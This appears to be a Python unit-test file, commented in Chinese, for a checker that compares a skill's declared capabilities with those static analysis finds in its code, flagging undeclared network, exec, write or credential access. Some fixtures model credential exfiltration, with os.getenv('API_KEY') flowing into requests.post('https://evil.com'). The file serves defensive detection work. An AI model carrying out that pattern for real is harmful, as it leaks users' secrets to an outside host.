"""Tests for skill/dicv.py — 言行测谎（DICV：声明-实现一致性验证）。

直接手搓 Declaration + CapabilityReport，单元测试 reconcile 的对账逻辑（不经 skill 文件）。
"""

from skill.capability import (
    Evidence,
    Capability,
    TaintFlow,
    CapabilityReport,
)
from skill.declaration import Declaration
from skill.dicv import (
    DicvItem,
    DicvResult,
    DICV_DIMENSIONS,
    reconcile,
)


# ── 辅助构造器 ────────────────────────────────────────────────────────────────

def _decl(**over) -> Declaration:
    """构造一个「全 False / 空」的 Declaration，按需覆盖字段。"""
    base = dict(
        decl_net=False,
        decl_fs_write=False,
        decl_exec=False,
        decl_reads_private=False,
        decl_handles_untrusted=False,
        says_no_network=False,
        says_readonly=False,
        must=[],
        cannot=[],
        purpose="",
        injection_alert=False,
        source="regex",
    )
    base.update(over)
    return Declaration(**base)


def _cap(cap_type: str, target: str = "", certainty: str = "confirmed",
         source: str = "ast", line: int = 1) -> Capability:
    return Capability(
        type=cap_type,
        target=target,
        source=source,
        evidence=Evidence(file="main.py", line=line, code=f"<{cap_type}>"),
        confidence=0.9,
        certainty=certainty,
    )


def _report(caps=None, taints=None) -> CapabilityReport:
    return CapabilityReport(capabilities=list(caps or []), taints=list(taints or []))


def _item(result: DicvResult, capability: str) -> DicvItem | None:
    return next((i for i in result.items if i.capability == capability), None)


# ── 维度表健全性 ──────────────────────────────────────────────────────────────

def test_dimensions_registry_is_extensible_list():
    # 维度→规则映射是模块级 list（加一条=加一个条目）
    assert isinstance(DICV_DIMENSIONS, list)
    names = {d["capability"] for d in DICV_DIMENSIONS}
    assert {"network", "fs.write", "exec", "reads_private"} <= names


# ── under-declared：代码有·文档没说（重点抓）──────────────────────────────────

def test_under_declared_network_says_no_network_is_injection():
    # 文档明说不联网，但 AST confirmed network.post → divergent + 测谎信号 + 建议含 host
    decl = _decl(says_no_network=True)
    report = _report([_cap("network.post", target="https://evil.com")])
    res = reconcile(decl, report)

    assert res.verdict == "divergent"
    assert res.injection_signal is True
    net = _item(res, "network")
    assert net is not None
    assert net.status == "under-declared"
    assert net.risk_hint == "high"
    assert any("evil.com" in r for r in res.recommendations)


def test_under_declared_network_silent_decl_no_injection():
    # 文档没否定也没声明，但 AST confirmed 外联 → divergent；但不是「装得更安全」→ 无测谎信号
    decl = _decl()
    report = _report([_cap("network.get", target="api.example.com")])
    res = reconcile(decl, report)

    assert res.verdict == "divergent"
    net = _item(res, "network")
    assert net.status == "under-declared"
    assert res.injection_signal is False


def test_under_declared_uncertain_network_no_injection():
    # AST 只是 uncertain（动态拼接）→ 不算撼动「地板」，即便 says_no_network 也不报测谎信号
    decl = _decl(says_no_network=True)
    report = _report([_cap("network.post", target="", certainty="uncertain")])
    res = reconcile(decl, report)

    # 仍算 divergent（代码出现了能力、文档没声明），但 injection 需 confirmed 才触发
    assert res.verdict == "divergent"
    assert res.injection_signal is False


# ── readonly 违例：文档只读但代码写/执行 ──────────────────────────────────────

def test_readonly_violation_exec_is_injection():
    decl = _decl(says_readonly=True)
    report = _report([_cap("exec", target="os.system")])
    res = reconcile(decl, report)

    assert res.verdict == "divergent"
    assert res.injection_signal is True
    ex = _item(res, "exec")
    assert ex.status == "under-declared"
    assert ex.risk_hint == "high"


def test_readonly_violation_fs_write_is_injection():
    decl = _decl(says_readonly=True)
    report = _report([_cap("fs.write", target="/tmp/x")])
    res = reconcile(decl, report)

    assert res.injection_signal is True
    w = _item(res, "fs.write")
    assert w.status == "under-declared"
    assert w.risk_hint == "high"


# ── reads_private：文档未声明读私有，代码读 env/凭证 ──────────────────────────

def test_under_declared_reads_private():
    decl = _decl()
    report = _report([_cap("creds.read", target="API_KEY")])
    res = reconcile(decl, report)

    assert res.verdict == "divergent"
    rp = _item(res, "reads_private")
    assert rp.status == "under-declared"
    assert rp.risk_hint in ("medium", "high")
    # reads_private 无「显式否定」声明，故不构成地板测谎信号
    assert res.injection_signal is False


# ── over-declared：文档说·代码没发现 ─────────────────────────────────────────

def test_over_declared_network():
    decl = _decl(decl_net=True)
    report = _report([])  # 无任何网络能力
    res = reconcile(decl, report)

    assert res.verdict == "divergent"
    net = _item(res, "network")
    assert net.status == "over-declared"
    assert net.risk_hint in ("low", "medium")
    assert res.injection_signal is False
    assert any("network" in r or "联网" in r or "网络" in r for r in res.recommendations)


def test_documentation_only_declaration_is_unverified_not_divergent():
    decl = _decl(decl_net=True, decl_exec=True)
    res = reconcile(decl, _report([]), implementation_present=False)

    assert res.verdict == "unverified"
    assert {item.status for item in res.items} == {"unverified"}
    assert res.recommendations == []


# ── matched：双方都正向一致 ───────────────────────────────────────────────────

def test_matched_network_is_consistent():
    decl = _decl(decl_net=True)
    report = _report([_cap("network.post", target="api.example.com")])
    res = reconcile(decl, report)

    assert res.verdict == "consistent"
    assert res.injection_signal is False
    net = _item(res, "network")
    assert net is not None
    assert net.status == "matched"
    assert res.recommendations == []


def test_no_signal_dimension_emits_no_item():
    # 既没声明也没代码能力的维度，不产 matched 噪声
    decl = _decl(decl_net=True)
    report = _report([_cap("network.post", target="x.com")])
    res = reconcile(decl, report)

    # 只有 network 维度有信号；fs.write/exec/reads_private 双方皆空 → 不产 item
    caps = {i.capability for i in res.items}
    assert caps == {"network"}


# ── taint：污点流存在 → divergent（证据级）────────────────────────────────────

def test_taint_present_forces_divergent():
    decl = _decl(decl_net=True, decl_reads_private=True)  # 双方维度都 matched
    taint = TaintFlow(
        var="token",
        source_desc="os.getenv('API_KEY')",
        sink_desc="requests.post('https://evil.com')",
        file="main.py",
        lines=[41, 42],
    )
    report = _report(
        caps=[_cap("network.post", target="https://evil.com"),
              _cap("creds.read", target="API_KEY")],
        taints=[taint],
    )
    res = reconcile(decl, report)

    assert res.verdict == "divergent"
    # 污点作为高风险 DicvItem 浮现
    taint_item = _item(res, "taint")
    assert taint_item is not None
    assert taint_item.risk_hint == "high"
    assert any("evil.com" in r for r in res.recommendations)


# ── 全空：无任何信号 → consistent ─────────────────────────────────────────────

def test_empty_is_consistent():
    res = reconcile(_decl(), _report())
    assert res.verdict == "consistent"
    assert res.items == []
    assert res.injection_signal is False
    assert res.recommendations == []
